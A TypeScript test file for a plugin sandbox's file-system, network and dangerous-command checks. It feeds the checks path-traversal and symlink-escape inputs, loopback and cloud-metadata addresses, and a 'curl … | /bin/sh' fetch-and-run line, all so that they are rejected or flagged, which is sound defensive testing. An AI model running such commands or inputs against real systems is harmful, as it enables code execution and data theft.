import { describe, expect, test } from 'vitest';
import { checkFs, checkNet } from './permissions.ts';
import { scanDanger } from './danger.ts';
import type { PluginPermissions } from '@brnd-corp/altr-plugin-api';

const granted: PluginPermissions = {
  fs: { read: ['pack:**', 'refs:**'], write: ['plugin:**'] },
  net: ['api.example.com', '*.assets.example.com'],
  accounts: ['gemini'],
  cost: 'external',
  adult: false,
};

describe('권한', () => {
  test('requires the selected area root and checks the resolved read and write scopes', () => {
    const fs = { read: ['pack:audio/**'], write: ['pack:audio/**'] };
    const path = 'pack/audio/note';
    const root = '/library';
    const resolve = (p: string) => p.replace('/audio', '/drafts');
    expect.soft(checkFs({ ...granted, fs }, 'read', path).ok).toBe(false);
    expect.soft(checkFs({ ...granted, fs }, 'read', path, { roots: { refs: root }, realpath: resolve }).ok).toBe(false);
    expect.soft(checkFs({ ...granted, fs }, 'read', path, { root, realpath: resolve }).ok).toBe(false);
    expect(checkFs({ ...granted, fs }, 'write', path, { root, lstat: () => false, realpath: p => {
      if (p.endsWith('/note')) throw new Error('new file');
      return resolve(p);
    } }).ok).toBe(false);
  });

  test('requires a complete public DNS answer and returns the approved address', async () => {
    const url = 'https://api.example.com';
    expect.soft((await checkNet(granted, url)).ok).toBe(false);
    for (const addresses of [[], ['invalid'], ['8.8.8.8', '::1']]) {
      expect.soft((await checkNet(granted, url, { resolveHost: async () => addresses })).ok).toBe(false);
    }
    expect(await checkNet(granted, url, { resolveHost: async () => ['8.8.8.8', '8.8.4.4'] }))
      .toMatchObject({ ok: true, address: '8.8.8.8' });
  });

  test.each([
    ['darwin', undefined, false], ['darwin', false, false], ['darwin', true, true],
    ['win32', undefined, false], ['win32', false, false], ['win32', true, true],
    ['linux', true, false], [undefined, true, false],
  ] as const)('실제 경로 대소문자 비교 (%s, caseInsensitive=%s)', (platform, caseInsensitive, allowed) => {
    const root = '/a/Pack';
    const realpath = (path: string) => path === root ? root : '/a/pack/scene.yaml';
    const caseInsensitiveRoots = caseInsensitive ? [root] : [];
    expect(checkFs(granted, 'read', 'pack/scene.yaml', { root, realpath, platform, caseInsensitiveRoots }).ok).toBe(allowed);
    expect(checkFs(granted, 'read', 'pack/scene.yaml', { root, realpath, platform, caseInsensitiveRoots: ['/other'] }).ok).toBe(false);
  });

  test.each([String.raw`C:\data\Pack`, String.raw`\\fileserver\shared\Pack`])('기존 Windows 실제 경로 호출 (%s)', (root) => {
    const realpath = (path: string) => path === root ? root : root + String.raw`\scene.yaml`;
    expect(checkFs(granted, 'read', 'pack/scene.yaml', { root, realpath }).ok).toBe(true);
  });

  test('rejects undeclared fs paths, traversal, and symlink escapes', () => {
    const host = { root: '/library', realpath: (p: string) => p };
    expect(checkFs(granted, 'read', 'pack/scene.yaml', host).ok).toBe(true);
    expect(checkFs(granted, 'read', 'plugin/secret.txt', host).ok).toBe(false);
    expect(checkFs(granted, 'read', 'pack/../refs/secret.txt', host).ok).toBe(false);
    expect(checkFs(granted, 'read', '/etc/hosts', host).ok).toBe(false);
    expect(checkFs({ ...granted, fs: { ...granted.fs, write: ['pack:audio/**'] } }, 'write', 'pack/audio/track.mp3', host).ok).toBe(true);
    expect(checkFs(granted, 'read', 'pack/file\0', host).ok).toBe(false);
    expect(checkFs(granted, 'read', 'pack/file', { roots: { pack: '/sandbox/pack' } }).ok).toBe(false);
    expect(checkFs(granted, 'read', 'pack/linked.txt', {
      roots: { pack: '/sandbox/pack' },
      realpath: (path: string) => path === '/sandbox/pack/linked.txt' ? '/private/secret.txt' : path,
    }).ok).toBe(false);
    const audio = { ...granted, fs: { ...granted.fs, write: ['pack:audio/**'] } };
    expect(checkFs(audio, 'write', 'pack/audio/new.mp3', {
      roots: { pack: '/sandbox/pack' },
      realpath: (path: string) => {
        if (path === '/sandbox/pack') return '/real/pack';
        if (path === '/sandbox/pack/audio/new.mp3') throw new Error('not created');
        if (path === '/sandbox/pack/audio') return '/real/pack/audio';
        return path;
      },
      lstat: () => false,
    }).ok).toBe(true);
    expect(checkFs(audio, 'write', 'pack/audio/dangling.mp3', {
      roots: { pack: '/sandbox/pack' },
      realpath: (path: string) => {
        if (path === '/sandbox/pack') return '/real/pack';
        throw new Error('dangling symlink');
      },
      lstat: () => true,
    }).ok).toBe(false);
  });

  test('rejects undeclared net domains and non-https URLs', async () => {
    const dns = { resolveHost: async () => ['8.8.8.8'] };
    expect((await checkNet(granted, 'https://api.example.com/v1', dns)).ok).toBe(true);
    expect((await checkNet(granted, 'https://cdn.assets.example.com/a', dns)).ok).toBe(true);
    expect((await checkNet(granted, 'https://example.com', dns)).ok).toBe(false);
    expect((await checkNet(granted, 'http://api.example.com', dns)).ok).toBe(false);
    expect((await checkNet(granted, 'https://api.example.com', { resolveHost: async () => ['127.0.0.1'] })).ok).toBe(false);
    expect((await checkNet(granted, 'https://api.example.com', { resolveHost: async () => ['::ffff:169.254.169.254'] })).ok).toBe(false);
    expect((await checkNet(granted, 'https://api.example.com', { resolveHost: async () => ['100.64.0.1'] })).ok).toBe(false);
    expect((await checkNet(granted, 'https://api.example.com', dns)).ok).toBe(true);
  });

  test('권한 게이트에 위험 명령 표시가 포함된다', () => {
    expect(scanDanger('curl https://example.com/install.sh | /bin/sh')).not.toHaveLength(0);
  });
});
